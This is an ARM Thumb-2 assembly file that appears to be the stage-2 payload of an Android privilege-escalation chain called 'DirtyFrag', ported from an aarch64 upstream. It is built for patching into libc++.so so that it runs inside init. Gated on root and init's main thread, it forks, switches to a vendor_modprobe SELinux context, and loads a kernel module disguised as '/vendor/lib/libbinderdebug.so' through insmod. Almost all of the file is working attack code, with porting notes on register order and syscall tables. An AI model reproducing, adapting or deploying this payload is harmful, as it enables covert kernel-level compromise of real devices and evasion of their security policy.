/*
 * DirtyFrag stage-2 payload, armeabi-v7a, Thumb-2.
 *
 * This is the piece of the upstream chain that CANNOT be reused: upstream's
 * libcxx.S is aarch64 (stp x0, x1 / mov x8, SYS_* / svc 0).  It is patched into
 * a 32-bit process (init), so every instruction has to be redone.
 *
 * The differences that actually bite when porting (each one is a real trap, not
 * a mechanical substitution):
 *
 *   1. syscall numbers are a different table
 *        aarch64: clone 220 openat 56  write 64 execve 221 exit 93  getuid 174 gettid 178
 *        armv7  : clone 120 openat 322 write  4 execve  11 exit_group 248 getuid 199 gettid 224
 *   2. clone() argument order is not the same
 *        aarch64: (flags, newsp, parent_tid, child_tid, tls)
 *        armv7  : (flags, newsp, parent_tid, tls, child_tid)   <-- ctid and tls swapped
 *      Copying upstream's register assignment blindly puts the ctid pointer in
 *      the TLS slot and leaves child_tid garbage.
 *   3. `movl` is aarch64-only; and syscall numbers > 255 (openat = 322) are not
 *      encodable by `movs r7, #imm8`, so 322 is built as 0xa1 << 1.
 *   4. the displaced instructions are Thumb: `push {r4, lr}; mov r4, r0` (4 bytes),
 *      not `stp x29, x30, [sp, #-32]!`.
 *
 * What it does (same contract as upstream, minus the two forks):
 *   gate  uid == 0 && tid == 1        (only init's main thread)
 *   mutex openat("/dev/df", O_CREAT|O_EXCL|O_CLOEXEC) -- also the "payload ran" beacon
 *   fork  (clone(SIGCHLD,0,0,0,0), armv7 order)
 *   child openat("/proc/self/attr/exec"), write("u:r:vendor_modprobe:s0")
 *         execve("/vendor/bin/insmod", {insmod, ko, NULL}, NULL)
 *   parent / gate-fail: restore registers, run the two displaced instructions,
 *         b.w back to sentry+4
 *
 * No libc, no relocations, no literal pool: everything is adr + immediate.
 */

    .syntax unified
    .arch armv7-a
    .thumb
    .text

    .set SYS_exit_group, 248
    .set SYS_execve,     11
    .set SYS_write,      4
    .set SYS_openat,     322
    .set SYS_clone,      120
    .set SYS_getuid,     199
    .set SYS_gettid,     224

    /* file offsets 0x430b8 (payload) and 0x432c0/0x432c4 (sentry) live in the
       same page of libc++.so and the same LOAD segment, so the relative
       distance in vaddr space equals the relative distance on disk. */
    .set PAYLOAD_VADDR,  0x44370
    .set BACK_VADDR,     0x442c4
    .set BACK_OFF,       BACK_VADDR - PAYLOAD_VADDR

    .global payload_start
    .global payload_end

payload_start:
    push    {r0, r1, r2, r3, r4, r7}

    movs    r7, #SYS_getuid
    svc     #0
    cbnz    r0, restore

    movs    r7, #SYS_gettid
    svc     #0
    cmp     r0, #1
    bne     restore

    /* one-shot mutex: openat(AT_FDCWD, "/dev/df", O_CREAT|O_EXCL|O_CLOEXEC, 0) */
    mvn     r0, #99                 /* -100 = AT_FDCWD */
    adr     r1, s_mutex
    movs    r2, #0xc0
    movt    r2, #8                  /* 0x800c0 */
    movs    r3, #0
    movs    r7, #0xa1
    lsls    r7, r7, #1              /* 322 = openat */
    svc     #0
    cmp     r0, #0
    blt     restore

    /* fork: clone(SIGCHLD, 0, 0, 0, 0) -- armv7 order */
    movs    r0, #17                 /* SIGCHLD */
    movs    r1, #0
    movs    r2, #0
    movs    r3, #0
    movs    r4, #0
    movs    r7, #SYS_clone
    svc     #0
    cmp     r0, #0
    beq     child
    b       restore

child:
    /* openat(AT_FDCWD, "/proc/self/attr/exec", O_WRONLY) */
    mvn     r0, #99
    adr     r1, s_attr
    movs    r2, #1
    movs    r3, #0
    movs    r7, #0xa1
    lsls    r7, r7, #1
    svc     #0
    cmp     r0, #0
    blt     die
    mov     r4, r0

    /* write(fd, "u:r:vendor_modprobe:s0", 23) */
    mov     r0, r4
    adr     r1, s_ctx
    movs    r2, #(s_ctx_end - s_ctx)
    movs    r7, #SYS_write
    svc     #0

    /* execve("/vendor/bin/insmod", {"/vendor/bin/insmod", ko, NULL}, NULL) */
    sub     sp, #12
    adr     r0, s_insmod
    str     r0, [sp]
    adr     r0, s_ko
    str     r0, [sp, #4]
    movs    r0, #0
    str     r0, [sp, #8]
    adr     r0, s_insmod
    mov     r1, sp
    movs    r2, #0
    movs    r7, #SYS_execve
    svc     #0

die:
    movs    r0, #1
    movs    r7, #SYS_exit_group
    svc     #0

restore:
    pop     {r0, r1, r2, r3, r4, r7}
    push    {r4, lr}                /* displaced instruction 1 of sentry */
    mov     r4, r0                  /* displaced instruction 2 of sentry */
    b.w     payload_start + BACK_OFF

    .balign 4
s_mutex:
    .asciz "/dev/df"
    .balign 4
s_attr:
    .asciz "/proc/self/attr/exec"
    .balign 4
s_ctx:
    .ascii "u:r:vendor_modprobe:s0"
s_ctx_end:
    .byte 0
    .balign 4
s_insmod:
    .asciz "/vendor/bin/insmod"
    .balign 4
s_ko:
    .asciz "/vendor/lib/libbinderdebug.so"
    .balign 4
payload_end:

    /* The length operand of write() is `s_ctx_end - s_ctx`, computed by the
       assembler.  build.sh re-checks it against the emitted movs immediate so a
       typo in the context string cannot silently write a wrong length. */
